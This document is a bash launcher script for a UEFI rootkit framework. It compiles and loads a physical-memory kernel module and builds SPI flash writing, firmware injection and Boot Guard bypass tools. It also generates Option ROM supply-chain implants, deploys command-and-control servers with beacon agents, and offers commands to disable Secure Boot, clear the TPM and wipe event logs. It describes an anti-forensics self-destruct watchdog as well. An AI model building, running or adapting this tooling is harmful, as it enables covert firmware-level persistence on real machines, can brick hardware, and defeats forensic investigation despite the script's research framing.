#!/bin/bash
#
# UEFI Rootkit Framework - Master Launcher
# Comprehensive automation for all project stages
#

set -e

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$SCRIPT_DIR"

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
MAGENTA='\033[0;35m'
CYAN='\033[0;36m'
NC='\033[0m'

print_banner() {
    clear
    echo -e "${CYAN}"
    echo "╔══════════════════════════════════════════════════════════════╗"
    echo "║                                                              ║"
    echo "║         UEFI ROOTKIT FRAMEWORK - MASTER LAUNCHER            ║"
    echo "║                                                              ║"
    echo "║  Offensive Security Research - Firmware-Level Persistence    ║"
    echo "║  Ring -2 (SMM) & Ring 0 (Kernel) Privilege                  ║"
    echo "║                                                              ║"
    echo "╚══════════════════════════════════════════════════════════════╝"
    echo -e "${NC}"
}

print_stage_header() {
    echo -e "\n${MAGENTA}═══════════════════════════════════════════════════════════════${NC}"
    echo -e "${MAGENTA} $1${NC}"
    echo -e "${MAGENTA}═══════════════════════════════════════════════════════════════${NC}\n"
}

check_dependencies() {
    print_stage_header "CHECKING DEPENDENCIES"
    
    local missing_deps=0
    
    # Essential tools
    echo -e "${BLUE}[*] Checking essential tools...${NC}"
    for cmd in gcc make lspci setpci qemu-system-x86_64 qemu-img; do
        if command -v $cmd &> /dev/null; then
            echo -e "  ${GREEN}✓${NC} $cmd"
        else
            echo -e "  ${RED}✗${NC} $cmd (missing)"
            missing_deps=1
        fi
    done
    
    # Kernel headers
    echo -e "\n${BLUE}[*] Checking kernel headers...${NC}"
    if [ -d "/lib/modules/$(uname -r)/build" ]; then
        echo -e "  ${GREEN}✓${NC} Kernel headers for $(uname -r)"
    else
        echo -e "  ${RED}✗${NC} Kernel headers missing"
        echo -e "    Install with: sudo apt install linux-headers-$(uname -r)"
        missing_deps=1
    fi
    
    # OVMF firmware
    echo -e "\n${BLUE}[*] Checking OVMF firmware...${NC}"
    if [ -f "/usr/share/OVMF/OVMF_CODE.fd" ] && [ -f "/usr/share/OVMF/OVMF_VARS.fd" ]; then
        echo -e "  ${GREEN}✓${NC} OVMF firmware"
    else
        echo -e "  ${YELLOW}⚠${NC}  OVMF firmware missing (needed for QEMU testing)"
        echo -e "    Install with: sudo apt install ovmf"
    fi
    
    # EDK2 (optional)
    echo -e "\n${BLUE}[*] Checking EDK2 environment...${NC}"
    if [ -d "$HOME/edk2" ]; then
        echo -e "  ${GREEN}✓${NC} EDK2 found at ~/edk2"
    else
        echo -e "  ${YELLOW}⚠${NC}  EDK2 not found (optional - for UEFI payload compilation)"
        echo -e "    Clone with: git clone https://github.com/tianocore/edk2.git ~/edk2"
    fi
    
    if [ $missing_deps -eq 1 ]; then
        echo -e "\n${RED}[!] Missing required dependencies${NC}"
        echo -e "${YELLOW}[*] Install with: sudo apt install build-essential linux-headers-\$(uname -r) qemu-system-x86 ovmf${NC}\n"
        return 1
    fi
    
    echo -e "\n${GREEN}[+] All essential dependencies satisfied${NC}"
    return 0
}

compile_stage1() {
    print_stage_header "STAGE 1: KERNEL MODULE COMPILATION"
    
    cd "${SCRIPT_DIR}/stage1_os_infection"
    
    echo -e "${BLUE}[*] Compiling physmem_access kernel module...${NC}"
    make clean &>/dev/null || true
    make
    
    if [ -f "physmem_access.ko" ]; then
        echo -e "${GREEN}[+] Kernel module compiled: physmem_access.ko${NC}"
        echo -e "${BLUE}[*] Module info:${NC}"
        modinfo physmem_access.ko | grep -E "^(filename|description|author|license):"
    else
        echo -e "${RED}[!] Kernel module compilation failed${NC}"
        return 1
    fi
    
    cd "$SCRIPT_DIR"
}

compile_stage3() {
    print_stage_header "STAGE 3: FIRMWARE TOOLS COMPILATION"
    
    # Compile SPI flash tool
    cd "${SCRIPT_DIR}/stage3_firmware_injection"
    echo -e "${BLUE}[*] Compiling flash_spi tool...${NC}"
    make clean &>/dev/null || true
    make
    
    if [ -f "flash_spi" ]; then
        echo -e "${GREEN}[+] SPI flash tool compiled: flash_spi${NC}"
    else
        echo -e "${RED}[!] flash_spi compilation failed${NC}"
        return 1
    fi
    
    # Compile FIT patcher
    echo -e "${BLUE}[*] Compiling fit_patcher tool...${NC}"
    gcc -o fit_patcher fit_patcher.c -Wall -Wextra
    
    if [ -f "fit_patcher" ]; then
        echo -e "${GREEN}[+] FIT patcher compiled: fit_patcher${NC}"
    else
        echo -e "${YELLOW}[!] fit_patcher compilation failed (non-critical)${NC}"
    fi
    
    # Compile firmware injector
    cd "${SCRIPT_DIR}/utils"
    echo -e "${BLUE}[*] Compiling fw_injector tool...${NC}"
    make clean &>/dev/null || true
    make
    
    if [ -f "../stage3_firmware_injection/fw_injector" ]; then
        echo -e "${GREEN}[+] Firmware injector compiled: fw_injector${NC}"
    else
        echo -e "${RED}[!] fw_injector compilation failed${NC}"
        return 1
    fi
    
    cd "$SCRIPT_DIR"
}

compile_stage2() {
    print_stage_header "STAGE 2: UEFI PAYLOAD COMPILATION"
    
    if [ ! -d "$HOME/edk2" ]; then
        echo -e "${YELLOW}[!] EDK2 not found at ~/edk2${NC}"
        echo -e "${YELLOW}[*] Skipping UEFI payload compilation${NC}"
        echo -e "${BLUE}[*] To enable: git clone https://github.com/tianocore/edk2.git ~/edk2${NC}"
        return 0
    fi
    
    # Link ImplantPkg into EDK2
    if [ ! -L "$HOME/edk2/ImplantPkg" ]; then
        echo -e "${BLUE}[*] Linking ImplantPkg into EDK2...${NC}"
        ln -sf "${SCRIPT_DIR}/stage2_uefi_payload/edk2" "$HOME/edk2/ImplantPkg"
    fi
    
    # Setup EDK2 environment
    cd "$HOME/edk2"
    echo -e "${BLUE}[*] Setting up EDK2 environment...${NC}"
    source edksetup.sh &>/dev/null
    
    # Compile ImplantDxe
    echo -e "${BLUE}[*] Compiling ImplantDxe.efi...${NC}"
    build -a X64 -t GCC5 -p ImplantPkg/ImplantPkg.dsc -m ImplantPkg/ImplantDxe/ImplantDxe.inf &>/dev/null
    
    if [ -f "Build/ImplantPkg/DEBUG_GCC5/X64/ImplantDxe.efi" ]; then
        cp Build/ImplantPkg/DEBUG_GCC5/X64/ImplantDxe.efi "${SCRIPT_DIR}/stage2_uefi_payload/"
        echo -e "${GREEN}[+] UEFI payload compiled: ImplantDxe.efi${NC}"
    else
        echo -e "${RED}[!] ImplantDxe.efi compilation failed${NC}"
    fi
    
    # Compile ImplantSmm if it exists
    if [ -f "ImplantPkg/ImplantSmm/ImplantSmm.inf" ]; then
        echo -e "${BLUE}[*] Compiling ImplantSmm.efi...${NC}"
        build -a X64 -t GCC5 -p ImplantPkg/ImplantPkg.dsc -m ImplantPkg/ImplantSmm/ImplantSmm.inf &>/dev/null
        
        if [ -f "Build/ImplantPkg/DEBUG_GCC5/X64/ImplantSmm.efi" ]; then
            cp Build/ImplantPkg/DEBUG_GCC5/X64/ImplantSmm.efi "${SCRIPT_DIR}/stage2_uefi_payload/"
            echo -e "${GREEN}[+] SMM payload compiled: ImplantSmm.efi${NC}"
        fi
    fi
    
    cd "$SCRIPT_DIR"
}

compile_all() {
    print_stage_header "COMPILING ALL COMPONENTS"
    
    compile_stage1 || true
    compile_stage3 || true
    compile_stage2 || true
    
    echo -e "\n${GREEN}[+] Compilation complete${NC}"
    echo -e "${BLUE}[*] Press Enter to continue...${NC}"
    read
}

run_hardware_test() {
    print_stage_header "HARDWARE TESTING MODE"
    
    echo -e "${RED}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${RED}║                    ⚠️  WARNING  ⚠️                           ║${NC}"
    echo -e "${RED}║                                                              ║${NC}"
    echo -e "${RED}║  This mode accesses REAL HARDWARE and SPI flash controller   ║${NC}"
    echo -e "${RED}║  Writing to flash can PERMANENTLY BRICK your system          ║${NC}"
    echo -e "${RED}║  Only use for authorized security testing                    ║${NC}"
    echo -e "${RED}║                                                              ║${NC}"
    echo -e "${RED}╚══════════════════════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${YELLOW}Do you want to continue? [yes/NO]${NC}"
    read -r confirm
    
    if [ "$confirm" != "yes" ]; then
        echo -e "${BLUE}[*] Cancelled${NC}"
        return
    fi
    
    # Load kernel module
    echo -e "\n${BLUE}[*] Loading physmem_access kernel module...${NC}"
    if lsmod | grep -q physmem_access; then
        echo -e "${YELLOW}[*] Module already loaded${NC}"
    else
        sudo insmod stage1_os_infection/physmem_access.ko
        sudo chmod 666 /dev/physmem
        echo -e "${GREEN}[+] Module loaded, /dev/physmem created${NC}"
    fi
    
    # Detect SPI controller
    echo -e "\n${BLUE}[*] Detecting SPI controller...${NC}"
    lspci | grep -i "eSPI\|LPC"
    
    echo -e "\n${BLUE}[*] Reading SPI base address...${NC}"
    SPI_BAR=$(sudo setpci -s 00:1f.5 10.L 2>/dev/null || echo "not found")
    echo -e "  SPI BAR: ${GREEN}0x${SPI_BAR}${NC}"
    
    # Hardware operations menu
    while true; do
        echo -e "\n${CYAN}Hardware Operations:${NC}"
        echo -e "  ${BLUE}1${NC}) Read flash information"
        echo -e "  ${BLUE}2${NC}) Backup firmware (read-only, safe)"
        echo -e "  ${RED}3${NC}) Write firmware (DANGEROUS)"
        echo -e "  ${BLUE}4${NC}) Unload kernel module"
        echo -e "  ${BLUE}0${NC}) Return to main menu"
        echo ""
        echo -n "Select option: "
        read -r hw_choice
        
        case $hw_choice in
            1)
                echo -e "\n${BLUE}[*] Reading flash controller status...${NC}"
                sudo ./stage3_firmware_injection/flash_spi --info || true
                ;;
            2)
                echo -e "\n${BLUE}[*] Backing up firmware...${NC}"
                echo -e "${YELLOW}[*] This will read the entire SPI flash (may take 30-60 seconds)${NC}"
                sudo ./stage3_firmware_injection/flash_spi --read firmware_backup_$(date +%Y%m%d_%H%M%S).bin || true
                ;;
            3)
                echo -e "\n${RED}[!] FIRMWARE WRITE OPERATION${NC}"
                echo -e "${RED}[!] This can PERMANENTLY BRICK your system${NC}"
                
                fw_path=$(ls -t firmware_backup_*.bin 2>/dev/null | head -n1)
                if [ -z "$fw_path" ]; then
                    echo -e "${RED}[!] No firmware backup found${NC}"
                    echo -e "${YELLOW}[*] Create a backup first (option 2)${NC}"
                    continue
                fi
                
                echo -e "${BLUE}[*] Using firmware: ${GREEN}${fw_path}${NC}"
                echo -e "${YELLOW}[*] Type 'I UNDERSTAND THE RISK' to continue:${NC}"
                read -r risk_confirm
                if [ "$risk_confirm" = "I UNDERSTAND THE RISK" ]; then
                    sudo ./stage3_firmware_injection/flash_spi --write "$fw_path"
                else
                    echo -e "${BLUE}[*] Cancelled${NC}"
                fi
                ;;
            4)
                echo -e "\n${BLUE}[*] Unloading kernel module...${NC}"
                sudo rmmod physmem_access
                echo -e "${GREEN}[+] Module unloaded${NC}"
                return
                ;;
            0)
                return
                ;;
        esac
    done
}

c2_server_menu() {
    print_stage_header "C2 SERVER MANAGEMENT"
    
    echo -e "${GREEN}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${GREEN}║  Production-Grade Command & Control Infrastructure          ║${NC}"
    echo -e "${GREEN}║  Flask Backend + React Frontend + Bridge Agents             ║${NC}"
    echo -e "${GREEN}╚══════════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    while true; do
        echo -e "\n${CYAN}C2 Server Operations:${NC}"
        echo -e "  ${BLUE}1${NC}) Deploy C2 infrastructure (Docker)"
        echo -e "  ${BLUE}2${NC}) Build bridge agents (uefi_beacond, wmi_collector)"
        echo -e "  ${BLUE}3${NC}) Build NVRAM C2 client"
        echo -e "  ${BLUE}4${NC}) View C2 server status"
        echo -e "  ${BLUE}5${NC}) Create operator account"
        echo -e "  ${BLUE}6${NC}) View C2 logs"
        echo -e "  ${BLUE}7${NC}) Stop C2 infrastructure"
        echo -e "  ${BLUE}8${NC}) Open C2 dashboard"
        echo -e "  ${BLUE}0${NC}) Return to main menu"
        echo ""
        echo -n "Select option: "
        read -r c2_choice
        
        case $c2_choice in
            1)
                echo -e "\n${CYAN}Deploying C2 Infrastructure${NC}"
                echo -e "${BLUE}[*] Checking prerequisites...${NC}"
                
                if command -v podman &> /dev/null; then
                    echo -e "${BLUE}[*] Using Podman${NC}"
                    CONTAINER_CMD="podman"
                    COMPOSE_CMD="podman-compose"
                    if ! command -v podman-compose &> /dev/null; then
                        COMPOSE_CMD="podman compose"
                    fi
                elif command -v docker &> /dev/null; then
                    echo -e "${BLUE}[*] Using Docker${NC}"
                    CONTAINER_CMD="docker"
                    COMPOSE_CMD="docker-compose"
                else
                    echo -e "${RED}[!] No container runtime installed${NC}"
                    echo -e "${YELLOW}[*] Install with: sudo apt install podman podman-compose${NC}"
                    continue
                fi
                
                cd "${SCRIPT_DIR}/c2_server"
                
                # Generate certificates if not exist
                if [ ! -f "backend/certs/server.crt" ]; then
                    echo -e "${BLUE}[*] Generating TLS certificates...${NC}"
                    mkdir -p backend/certs
                    openssl req -x509 -newkey rsa:4096 -nodes \
                        -keyout backend/certs/server.key \
                        -out backend/certs/server.crt \
                        -days 365 \
                        -subj "/C=US/ST=State/L=City/O=C2/CN=c2.local" 2>/dev/null
                    chmod 600 backend/certs/server.key
                fi
                
                # Generate environment variables if not exist
                if [ ! -f ".env" ]; then
                    echo -e "${BLUE}[*] Generating environment variables...${NC}"
                    cat > .env <<EOF
C2_SECRET_KEY=$(openssl rand -hex 32)
JWT_SECRET_KEY=$(openssl rand -hex 32)
C2_MASTER_KEY=$(openssl rand -hex 32)
EOF
                    chmod 600 .env
                fi
                
                echo -e "${BLUE}[*] Starting containers...${NC}"
                $COMPOSE_CMD up -d
                
                echo -e "\n${GREEN}[+] C2 infrastructure deployed${NC}"
                echo -e "${CYAN}[*] Initialize database with: $CONTAINER_CMD exec -it c2_backend flask init-db${NC}"
                echo -e "${CYAN}[*] Create operator with: $CONTAINER_CMD exec -it c2_backend flask create-operator${NC}"
                echo -e "${CYAN}[*] Access dashboard at: https://localhost:8040${NC}"
                
                cd "$SCRIPT_DIR"
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
                ;;
            2)
                echo -e "\n${CYAN}Building Bridge Agents${NC}"
                cd "${SCRIPT_DIR}/c2_server/agents"
                
                echo -e "${BLUE}[*] Building uefi_beacond (Linux)...${NC}"
                make clean 2>/dev/null || true
                make
                
                if [ -f "uefi_beacond" ]; then
                    echo -e "${GREEN}[+] uefi_beacond built successfully ($(stat -c%s uefi_beacond | numfmt --to=iec-i --suffix=B))${NC}"
                    echo -e "${CYAN}[*] Install with: sudo make install${NC}"
                else
                    echo -e "${RED}[!] Build failed${NC}"
                fi
                
                echo -e "\n${YELLOW}[*] wmi_collector.c available for Windows compilation${NC}"
                echo -e "${CYAN}[*] Compile on Windows with: cl /EHsc /MD wmi_collector.c /link wbemuuid.lib ole32.lib${NC}"
                
                cd "$SCRIPT_DIR"
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
                ;;
            3)
                echo -e "\n${CYAN}Building NVRAM C2 Client${NC}"
                cd "${SCRIPT_DIR}/utils"
                
                echo -e "${BLUE}[*] Compiling nvram_c2_client...${NC}"
                gcc -Wall -Wextra -O2 nvram_c2_client.c -o nvram_c2_client 2>&1
                
                if [ -f "nvram_c2_client" ]; then
                    echo -e "${GREEN}[+] nvram_c2_client built successfully ($(stat -c%s nvram_c2_client | numfmt --to=iec-i --suffix=B))${NC}"
                    echo -e "\n${CYAN}Available commands (12):${NC}"
                    echo -e "  disable-secureboot  - Disable Secure Boot"
                    echo -e "  clear-tpm           - Clear TPM configuration"
                    echo -e "  disable-password    - Remove BIOS password"
                    echo -e "  enable-legacy       - Enable legacy boot"
                    echo -e "  force-spi-unlock    - Force SPI unlock via SMM"
                    echo -e "  modify-boot-order   - Modify UEFI boot order"
                    echo -e "  clear-event-log     - Clear BIOS event log"
                    echo -e "  status              - Check C2 variable status"
                    echo -e "  clear               - Clear C2 variable"
                    echo -e "\n${CYAN}Usage: sudo ./nvram_c2_client <command>${NC}"
                else
                    echo -e "${RED}[!] Build failed${NC}"
                fi
                
                cd "$SCRIPT_DIR"
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
                ;;
            4)
                echo -e "\n${CYAN}C2 Server Status${NC}"
                cd "${SCRIPT_DIR}/c2_server"
                if command -v podman &> /dev/null; then
                    COMPOSE_CMD="podman-compose"
                    command -v podman-compose &> /dev/null || COMPOSE_CMD="podman compose"
                else
                    COMPOSE_CMD="docker-compose"
                fi
                $COMPOSE_CMD ps
                cd "$SCRIPT_DIR"
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
                ;;
            5)
                echo -e "\n${CYAN}Creating Operator Account${NC}"
                if command -v podman &> /dev/null; then
                    podman exec -it c2_backend flask create-operator
                else
                    docker exec -it c2_backend flask create-operator
                fi
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
                ;;
            6)
                echo -e "\n${CYAN}C2 Server Logs${NC}"
                echo -e "  ${BLUE}1${NC}) Backend logs"
                echo -e "  ${BLUE}2${NC}) Frontend logs"
                echo -e "  ${BLUE}3${NC}) All logs"
                echo ""
                echo -n "Select: "
                read -r log_choice
                
                cd "${SCRIPT_DIR}/c2_server"
                if command -v podman &> /dev/null; then
                    COMPOSE_CMD="podman-compose"
                    command -v podman-compose &> /dev/null || COMPOSE_CMD="podman compose"
                else
                    COMPOSE_CMD="docker-compose"
                fi
                case $log_choice in
                    1) $COMPOSE_CMD logs -f --tail=50 backend ;;
                    2) $COMPOSE_CMD logs -f --tail=50 frontend ;;
                    3) $COMPOSE_CMD logs -f --tail=50 ;;
                esac
                cd "$SCRIPT_DIR"
                ;;
            7)
                echo -e "\n${RED}[!] Stopping C2 infrastructure${NC}"
                echo -n "Continue? [yes/NO]: "
                read -r confirm
                if [ "$confirm" = "yes" ]; then
                    cd "${SCRIPT_DIR}/c2_server"
                    if command -v podman &> /dev/null; then
                        COMPOSE_CMD="podman-compose"
                        command -v podman-compose &> /dev/null || COMPOSE_CMD="podman compose"
                    else
                        COMPOSE_CMD="docker-compose"
                    fi
                    $COMPOSE_CMD down
                    cd "$SCRIPT_DIR"
                    echo -e "${GREEN}[+] C2 infrastructure stopped${NC}"
                fi
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
                ;;
            8)
                echo -e "\n${CYAN}Opening C2 Dashboard${NC}"
                echo -e "${BLUE}[*] URL: https://localhost:8040${NC}"
                
                if command -v xdg-open &> /dev/null; then
                    xdg-open https://localhost:8040 2>/dev/null &
                elif command -v firefox &> /dev/null; then
                    firefox https://localhost:8040 2>/dev/null &
                elif command -v chromium &> /dev/null; then
                    chromium https://localhost:8040 2>/dev/null &
                else
                    echo -e "${YELLOW}[*] Open manually in browser: https://localhost:8040${NC}"
                fi
                
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
                ;;
            0)
                break
                ;;
            *)
                echo -e "${RED}[!] Invalid option${NC}"
                sleep 1
                ;;
        esac
    done
}

advanced_tools_menu() {
    print_stage_header "ADVANCED OFFENSIVE TOOLS"
    
    echo -e "${YELLOW}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${YELLOW}║  Nation-State Level Persistence & Evasion Techniques        ║${NC}"
    echo -e "${YELLOW}║  Authorized Security Research Only                          ║${NC}"
    echo -e "${YELLOW}╚══════════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    while true; do
        echo -e "\n${CYAN}Advanced Tools:${NC}"
        echo -e "  ${GREEN}1${NC}) ${GREEN}C2 Server Management (Phase 11)${NC}"
        echo -e "  ${BLUE}2${NC}) FIT Patcher (Boot Guard Bypass)"
        echo -e "  ${BLUE}3${NC}) Option ROM Generator (Supply Chain Persistence)"
        echo -e "  ${BLUE}4${NC}) View Covert C2 Channels Info"
        echo -e "  ${BLUE}5${NC}) View Anti-Forensics Watchdog Info"
        echo -e "  ${BLUE}6${NC}) Run Tier-0 Validation Framework"
        echo -e "  ${BLUE}0${NC}) Return to main menu"
        echo ""
        echo -n "Select option: "
        read -r adv_choice
        
        case $adv_choice in
            1)
                c2_server_menu
                ;;
            2)
                echo -e "\n${CYAN}FIT Patcher - Boot Guard Bypass${NC}"
                echo -e "${BLUE}[*] Manipulates Flash Image Table to disable Intel Boot Guard${NC}"
                echo ""
                
                if [ ! -f "stage3_firmware_injection/fit_patcher" ]; then
                    echo -e "${RED}[!] fit_patcher not compiled${NC}"
                    echo -e "${BLUE}[*] Run 'Compile all components' first${NC}"
                    continue
                fi
                
                echo -e "${CYAN}Operations:${NC}"
                echo -e "  ${BLUE}1${NC}) Parse FIT table from firmware"
                echo -e "  ${BLUE}2${NC}) Bypass Boot Guard (create modified firmware)"
                echo -e "  ${BLUE}0${NC}) Back"
                echo ""
                echo -n "Select: "
                read -r fit_choice
                
                case $fit_choice in
                    1)
                        echo -n "Firmware file path: "
                        read -r fw_path
                        if [ -f "$fw_path" ]; then
                            ./stage3_firmware_injection/fit_patcher "$fw_path" --parse
                        else
                            echo -e "${RED}[!] File not found${NC}"
                        fi
                        ;;
                    2)
                        echo -n "Input firmware: "
                        read -r fw_in
                        echo -n "Output firmware: "
                        read -r fw_out
                        
                        if [ -f "$fw_in" ]; then
                            echo -e "${RED}[!] WARNING: This disables hardware root of trust${NC}"
                            echo -e "${YELLOW}[*] Continue? [yes/NO]${NC}"
                            read -r confirm
                            if [ "$confirm" = "yes" ]; then
                                ./stage3_firmware_injection/fit_patcher "$fw_in" --bypass-bootguard --output "$fw_out"
                            fi
                        else
                            echo -e "${RED}[!] File not found${NC}"
                        fi
                        ;;
                esac
                ;;
            3)
                echo -e "\n${CYAN}Option ROM Generator - Supply Chain Implant${NC}"
                echo -e "${BLUE}[*] Embeds UEFI payload into PCI Option ROM${NC}"
                echo -e "${BLUE}[*] Survives BIOS updates (Option ROMs rarely updated)${NC}"
                echo ""
                
                if [ ! -f "utils/gen_oprom.py" ]; then
                    echo -e "${RED}[!] gen_oprom.py not found${NC}"
                    continue
                fi
                
                echo -e "${CYAN}Common Device IDs:${NC}"
                echo -e "  Intel I210 NIC:      --vendor 0x8086 --device 0x1533"
                echo -e "  Realtek RTL8168:     --vendor 0x10EC --device 0x8168"
                echo -e "  Intel I350:          --vendor 0x8086 --device 0x1521"
                echo ""
                
                echo -n "UEFI payload (.efi): "
                read -r payload_path
                
                if [ ! -f "$payload_path" ]; then
                    echo -e "${RED}[!] Payload not found${NC}"
                    continue
                fi
                
                echo -n "Output ROM file: "
                read -r rom_output
                echo -n "Vendor ID (hex, e.g., 0x8086): "
                read -r vendor_id
                echo -n "Device ID (hex, e.g., 0x1533): "
                read -r device_id
                
                python3 utils/gen_oprom.py --payload "$payload_path" --output "$rom_output" --vendor "$vendor_id" --device "$device_id"
                ;;
            4)
                echo -e "\n${CYAN}Covert C2 Channels (ImplantSmm.c)${NC}"
                echo -e "${BLUE}════════════════════════════════════════${NC}"
                echo ""
                echo -e "${GREEN}Implemented Channels:${NC}"
                echo -e "  ${BLUE}1. NVRAM Variables${NC}"
                echo -e "     - Variable: SysFwUpdate / SysCfgData"
                echo -e "     - GUID: DEADBEEF-1337-4242-..."
                echo -e "     - Commands: C2EX, C2RD, C2WR"
                echo -e "     - Detection: EDR monitoring SetVariable()"
                echo ""
                echo -e "  ${BLUE}2. SMBus Side Channel${NC}"
                echo -e "     - I/O Base: 0x0400"
                echo -e "     - Low bandwidth signaling"
                echo -e "     - Detection: SMBus traffic analysis"
                echo ""
                echo -e "  ${BLUE}3. ACPI WMI Interface${NC}"
                echo -e "     - OS-side communication bridge"
                echo -e "     - Detection: Sysmon Event ID 19-21"
                echo ""
                echo -e "${YELLOW}Mitigation:${NC}"
                echo -e "  - Monitor NVRAM variable access patterns"
                echo -e "  - Analyze SMI latency anomalies"
                echo -e "  - Use TPM PCR 7 for SMM integrity"
                echo ""
                ;;
            5)
                echo -e "\n${CYAN}Anti-Forensics Watchdog (smm_watchdog.c)${NC}"
                echo -e "${BLUE}════════════════════════════════════════${NC}"
                echo ""
                echo -e "${GREEN}Detection Targets (16 signatures):${NC}"
                echo -e "  - CHIPSEC Framework"
                echo -e "  - Volatility / Rekall"
                echo -e "  - WinDbg / GDB"
                echo -e "  - IDA Pro / Ghidra"
                echo -e "  - PCILeech / Inception (DMA)"
                echo -e "  - FTK Imager / EnCase"
                echo ""
                echo -e "${GREEN}Self-Destruct Triggers:${NC}"
                echo -e "  - Forensic tool process detected"
                echo -e "  - Debug registers modified"
                echo -e "  - DMA attack detected (excessive CR3 changes)"
                echo -e "  - Detection threshold exceeded (5 events)"
                echo ""
                echo -e "${GREEN}Actions:${NC}"
                echo -e "  1. Wipe SMRAM implant code"
                echo -e "  2. Remove NVRAM configuration"
                echo -e "  3. Clear communication buffers"
                echo -e "  4. Unregister SMI handlers"
                echo -e "  5. Erase forensic traces"
                echo ""
                echo -e "${YELLOW}Detection (for attackers):${NC}"
                echo -e "  - SMI latency increases during scans"
                echo -e "  - System instability after tool launch"
                echo -e "  - NVRAM deletions logged by EDR"
                echo ""
                ;;
            6)
                echo -e "\n${CYAN}Running Tier-0 Validation Framework${NC}"
                echo -e "${BLUE}[*] Comprehensive framework verification and detection methods${NC}"
                echo ""
                
                if [ ! -f "${SCRIPT_DIR}/utils/tier0_validator.sh" ]; then
                    echo -e "${RED}[!] tier0_validator.sh not found${NC}"
                    echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                    read
                    continue
                fi
                
                echo -e "${YELLOW}[!] This script requires root for hardware checks${NC}"
                echo -n "Run as root? [yes/NO]: "
                read -r confirm
                
                if [ "$confirm" = "yes" ]; then
                    sudo bash "${SCRIPT_DIR}/utils/tier0_validator.sh"
                else
                    bash "${SCRIPT_DIR}/utils/tier0_validator.sh"
                fi
                
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
                ;;
            0)
                return
                ;;
        esac
        
        echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
        read
    done
}

run_qemu_test() {
    print_stage_header "QEMU TESTING MODE (SAFE)"
    
    cd "${SCRIPT_DIR}/qemu"
    
    echo -e "${GREEN}[+] Safe virtualized testing environment${NC}"
    echo -e "${BLUE}[*] No risk to real hardware${NC}"
    echo ""
    
    while true; do
        echo -e "\n${CYAN}QEMU Operations:${NC}"
        echo -e "  ${BLUE}1${NC}) Setup QEMU environment"
        echo -e "  ${BLUE}2${NC}) Run QEMU (standard mode)"
        echo -e "  ${BLUE}3${NC}) Run QEMU (debug mode)"
        echo -e "  ${BLUE}4${NC}) Run QEMU (UEFI Shell)"
        echo -e "  ${BLUE}5${NC}) Run QEMU (boot from ISO)"
        echo -e "  ${BLUE}6${NC}) Clean QEMU environment"
        echo -e "  ${BLUE}0${NC}) Return to main menu"
        echo ""
        echo -n "Select option: "
        read -r qemu_choice
        
        case $qemu_choice in
            1)
                ./run_qemu.sh setup
                ;;
            2)
                ./run_qemu.sh run
                ;;
            3)
                ./run_qemu.sh debug
                ;;
            4)
                ./run_qemu.sh shell
                ;;
            5)
                echo -n "ISO file path: "
                read -r iso_path
                if [ -f "$iso_path" ]; then
                    ./run_qemu.sh iso "$iso_path"
                else
                    echo -e "${RED}[!] ISO file not found${NC}"
                fi
                ;;
            6)
                echo -e "${YELLOW}[*] This will delete all QEMU data. Continue? [y/N]${NC}"
                read -r clean_confirm
                if [ "$clean_confirm" = "y" ]; then
                    ./run_qemu.sh clean
                fi
                ;;
            0)
                cd "$SCRIPT_DIR"
                return
                ;;
        esac
    done
}

show_status() {
    print_stage_header "PROJECT STATUS"
    
    echo -e "${YELLOW}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${YELLOW}║  Deployment Priority: Stage 0 (Supply Chain) is PRIMARY     ║${NC}"
    echo -e "${YELLOW}╚══════════════════════════════════════════════════════════════╝${NC}"
    
    echo -e "\n${YELLOW}⭐ Stage 0: Supply Chain Implantation (PRIMARY)${NC}"
    if [ -f "stage0_supply_chain/firmware_builder/build_supply_chain_firmware.sh" ]; then
        echo -e "  ${GREEN}✓${NC} Supply chain firmware builder"
    else
        echo -e "  ${RED}✗${NC} Supply chain builder missing"
    fi
    
    if [ -f "stage0_supply_chain/me_implant/me_modifier.py" ]; then
        echo -e "  ${GREEN}✓${NC} Intel ME implant modifier"
    else
        echo -e "  ${RED}✗${NC} ME modifier missing"
    fi
    
    if [ -f "stage0_supply_chain/DEPLOYMENT_PRIORITY.md" ]; then
        echo -e "  ${GREEN}✓${NC} Deployment priority documentation"
    else
        echo -e "  ${RED}✗${NC} Documentation missing"
    fi
    
    echo -e "\n${CYAN}Stage 1: Kernel Module (Fallback)${NC}"
    if [ -f "stage1_os_infection/physmem_access.ko" ]; then
        echo -e "  ${GREEN}✓${NC} physmem_access.ko ($(stat -c%s stage1_os_infection/physmem_access.ko | numfmt --to=iec-i --suffix=B))"
        if lsmod | grep -q physmem_access; then
            echo -e "  ${GREEN}✓${NC} Module currently loaded"
        else
            echo -e "  ${BLUE}○${NC} Module not loaded"
        fi
    else
        echo -e "  ${RED}✗${NC} Not compiled"
    fi
    
    echo -e "\n${CYAN}Stage 2: UEFI Payloads${NC}"
    if [ -f "stage2_uefi_payload/ImplantDxe.efi" ]; then
        echo -e "  ${GREEN}✓${NC} ImplantDxe.efi ($(stat -c%s stage2_uefi_payload/ImplantDxe.efi | numfmt --to=iec-i --suffix=B))"
    else
        echo -e "  ${RED}✗${NC} ImplantDxe.efi not compiled"
    fi
    
    if [ -f "stage2_uefi_payload/ImplantSmm.efi" ]; then
        echo -e "  ${GREEN}✓${NC} ImplantSmm.efi ($(stat -c%s stage2_uefi_payload/ImplantSmm.efi | numfmt --to=iec-i --suffix=B))"
    else
        echo -e "  ${YELLOW}⚠${NC}  ImplantSmm.efi not compiled"
    fi
    
